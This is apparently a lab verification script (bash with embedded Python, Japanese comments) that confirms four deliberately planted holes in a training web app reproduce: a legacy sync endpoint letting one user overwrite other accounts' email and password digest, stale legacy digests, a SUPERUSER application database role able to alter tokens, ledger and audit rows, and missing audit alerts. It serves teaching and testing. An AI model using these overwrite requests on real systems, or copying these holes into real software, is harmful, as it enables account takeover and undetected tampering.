#!/usr/bin/env bash
# main（脆弱な構成）で、教材として作った4つの穴が実際に再現できることを1件ずつ確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。最後に ALL VULNERABILITY REPRODUCTION CHECKS PASSED を出す。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23360}"
export LAB_BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
export LAB_TMP="$TMP_DIR"

# 検査用の小さな共通関数（標準ライブラリだけ。assert は使わない）
cat > "$TMP_DIR/labcheck.py" <<'PY'
import json, os, secrets, subprocess, sys, urllib.error, urllib.request

BASE = os.environ["LAB_BASE_URL"]
STATE = os.path.join(os.environ["LAB_TMP"], "state.json")

def fail(msg):
    print(f"FAIL: {msg}", file=sys.stderr)
    sys.exit(1)

def http(method, path, token=None, body=None):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def psql(sql):
    p = subprocess.run(
        ["docker", "compose", "exec", "-T", "db", "psql", "-U", "postgres", "-d", "lab_ledger",
         "-v", "ON_ERROR_STOP=1", "-t", "-A", "-c", sql],
        capture_output=True, text=True, timeout=60)
    if p.returncode != 0:
        fail(f"psql failed (rc={p.returncode}): {p.stderr.strip()[-300:]}")
    return p.stdout.strip()

def rows(sql):
    return json.loads(psql(f"SELECT coalesce(json_agg(t)::text, '[]') FROM ({sql}) t") or "[]")

def count(table):
    out = psql(f"SELECT count(*) FROM {table}")
    if not out.isdigit():
        fail(f"unexpected count output for {table}: {out!r}")
    return int(out)

def load_state():
    with open(STATE, encoding="utf-8") as f:
        return json.load(f)

def save_state(d):
    with open(STATE, "w", encoding="utf-8") as f:
        json.dump(d, f)

def new_run_id():
    return secrets.token_hex(4)
PY

echo "=== [0] Waiting for service readiness (${LAB_BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${LAB_BASE_URL}/ready" 2>/dev/null || true)"
  rc=0
  echo "$resp" | python3 -c '
import json, sys
try:
    d = json.load(sys.stdin)
except Exception:
    sys.exit(1)
if d.get("service") != "jusnity-profile-overwrite-lab":
    sys.exit(1)
if d.get("variant") != "vulnerable-main":
    v = d.get("variant")
    print(f"ERROR: found variant={v!r} on ready endpoint, expected vulnerable-main (run docker compose down -v on the other branch first)", file=sys.stderr)
    sys.exit(2)
sys.exit(0 if d.get("users_seeded") == 5 else 1)
' || rc=$?
  if [[ "$rc" -eq 0 ]]; then
    ready_ok=1
    break
  elif [[ "$rc" -eq 2 ]]; then
    exit 1
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-profile-overwrite-lab (vulnerable-main) did not become ready on ${LAB_BASE_URL} (another service on this port?)" >&2
  exit 1
fi

python3 - <<'PY'
import os, sys
sys.path.insert(0, os.environ["LAB_TMP"])
from labcheck import *
save_state({
    "run": new_run_id(),
    "pre_audit": count("lab_profile_audit"),
    "pre_alerts": count("lab_security_alerts"),
    "pre_outbox": count("lab_mail_outbox"),
})
PY

echo "=== [1] Layer 1: a logged-in outsider overwrites other users' registration data via the legacy sync endpoint ==="
python3 - <<'PY'
import json, os, sys
sys.path.insert(0, os.environ["LAB_TMP"])
from labcheck import *

st = load_state()
run = st["run"]
originals = {r["user_id"]: r for r in rows("SELECT user_id, nickname, email FROM lab_users WHERE user_id BETWEEN 1 AND 4 ORDER BY user_id")}
if sorted(originals) != [1, 2, 3, 4]:
    fail(f"seed users 1-4 not found: {sorted(originals)}")
ledger_before = rows("SELECT user_id, count(*) AS n, sum(amount) AS total FROM lab_ledger_entries WHERE user_id BETWEEN 1 AND 4 GROUP BY user_id ORDER BY user_id")

for uid in (1, 2, 3, 4):
    body = {
        "user_id": uid,
        "nickname": f"rewritten-{run}-{uid}",
        "email": f"rewritten-{run}-{uid}@example.invalid",
        "legacy_password_digest": f"LEGACY-ATTACK-{run}-{uid}",
    }
    code, text = http("POST", "/api/legacy/profile-sync", "tok_user_outsider", body)
    if code != 200:
        fail(f"expected outsider write to user {uid} to succeed on vulnerable main, got HTTP {code}: {text[:200]}")
    if json.loads(text) != {"result": "synced"}:
        fail(f"unexpected sync response: {text[:200]}")
    # 書き込みだけで、元の登録情報は応答に出てこない（読み取りはできない形）
    if originals[uid]["email"] in text or originals[uid]["nickname"] in text:
        fail(f"sync response unexpectedly contained the original data of user {uid}")

after = {r["user_id"]: r for r in rows("SELECT user_id, nickname, email, legacy_password_digest FROM lab_users WHERE user_id BETWEEN 1 AND 4 ORDER BY user_id")}
for uid in (1, 2, 3, 4):
    r = after[uid]
    if (r["nickname"], r["email"], r["legacy_password_digest"]) != (f"rewritten-{run}-{uid}", f"rewritten-{run}-{uid}@example.invalid", f"LEGACY-ATTACK-{run}-{uid}"):
        fail(f"user {uid} was not overwritten as expected: {r}")

# 家計簿のデータは書き換わっていない／今のログイン方式（トークン）は影響を受けない
if rows("SELECT user_id, count(*) AS n, sum(amount) AS total FROM lab_ledger_entries WHERE user_id BETWEEN 1 AND 4 GROUP BY user_id ORDER BY user_id") != ledger_before:
    fail("ledger entries changed unexpectedly")
code, text = http("GET", "/api/me", "tok_user_yamada")
if code != 200 or json.loads(text).get("email") != f"rewritten-{run}-1@example.invalid":
    fail(f"victim login check failed: HTTP {code} {text[:200]}")
print("REPRODUCED [1]: outsider (user 5) overwrote nickname / email / legacy digest of users 1-4; responses contained no original data; ledger unchanged; victims can still log in with the current token method.")
PY

echo "=== [2] Layer 2: unused legacy-auth password digests are still stored for every account ==="
python3 - <<'PY'
import os, subprocess, sys
sys.path.insert(0, os.environ["LAB_TMP"])
from labcheck import *

st = load_state()
p = subprocess.run(["docker", "compose", "exec", "-T", "db", "pg_dump", "-U", "postgres", "--data-only", "lab_ledger"],
                   capture_output=True, text=True, timeout=60)
if p.returncode != 0:
    fail(f"pg_dump failed: {p.stderr.strip()[-300:]}")
if "LEGACY-DEMO-DIGEST-0005" not in p.stdout:
    fail("expected the untouched legacy digest of user 5 in the DB dump")
for uid in (1, 2, 3, 4):
    if f"LEGACY-ATTACK-{st['run']}-{uid}" not in p.stdout:
        fail(f"expected the attacker-written legacy digest of user {uid} in the DB dump")
n = psql("SELECT count(*) FROM lab_users WHERE legacy_password_digest IS NOT NULL")
if n != "5":
    fail(f"expected 5 accounts with a legacy digest, got {n}")
print("REPRODUCED [2]: all 5 accounts still hold legacy-auth digests that the current login never uses (4 of them now attacker-written).")
PY

echo "=== [3] Layer 3: the application DB role is SUPERUSER and can tamper with credentials, ledger and audit tables ==="
docker compose exec -T api python3 - > "$TMP_DIR/priv.json" <<'PY'
import json, os, psycopg
out = {"is_super": None, "ok": {}}
with psycopg.connect(os.environ["DATABASE_URL"], autocommit=True) as conn:
    out["is_super"] = conn.execute("SELECT usesuper FROM pg_user WHERE usename = current_user").fetchone()[0]
    for name, sql in [
        ("update_account_ref", "UPDATE lab_users SET account_ref = account_ref WHERE user_id = 1"),
        ("insert_token", "INSERT INTO lab_account_tokens (token, user_id) VALUES ('tok_probe_only', 1)"),
        ("update_ledger", "UPDATE lab_ledger_entries SET amount = amount"),
        ("delete_audit", "DELETE FROM lab_profile_audit"),
    ]:
        try:
            conn.execute("BEGIN")
            conn.execute(sql)
            out["ok"][name] = True
        except psycopg.Error as e:
            out["ok"][name] = e.sqlstate
        finally:
            conn.execute("ROLLBACK")
print(json.dumps(out))
PY
python3 - "$TMP_DIR/priv.json" <<'PY'
import json, os, sys
sys.path.insert(0, os.environ["LAB_TMP"])
from labcheck import fail
d = json.loads(open(sys.argv[1], encoding="utf-8").read().strip().splitlines()[-1])
if d.get("is_super") is not True:
    fail(f"expected lab_app to be SUPERUSER on vulnerable main: {d}")
bad = {k: v for k, v in d["ok"].items() if v is not True}
if bad:
    fail(f"expected tamper statements to succeed (rolled back) on vulnerable main: {bad}")
print("REPRODUCED [3]: lab_app is SUPERUSER; account_ref / token / ledger / audit writes all succeed (each rolled back).")
PY

echo "=== [4] Layer 4: neither the overwrite attempts nor an e-mail change leave any record, alert or notice ==="
python3 - <<'PY'
import json, os, sys
sys.path.insert(0, os.environ["LAB_TMP"])
from labcheck import *

st = load_state()
body = {"email": f"self-change-{st['run']}@example.invalid"}
code, text = http("PATCH", "/api/me/profile", "tok_user_takahashi", body)
if code != 200 or json.loads(text).get("email") != body["email"]:
    fail(f"own e-mail change failed: HTTP {code} {text[:200]}")
added = (count("lab_profile_audit") - st["pre_audit"], count("lab_security_alerts") - st["pre_alerts"], count("lab_mail_outbox") - st["pre_outbox"])
if added != (0, 0, 0):
    fail(f"expected no new audit / alert / outbox rows on vulnerable main, got {added}")
print("REPRODUCED [4]: 4 cross-account writes and 1 e-mail change produced 0 audit rows, 0 alerts and 0 notices to the previous address.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
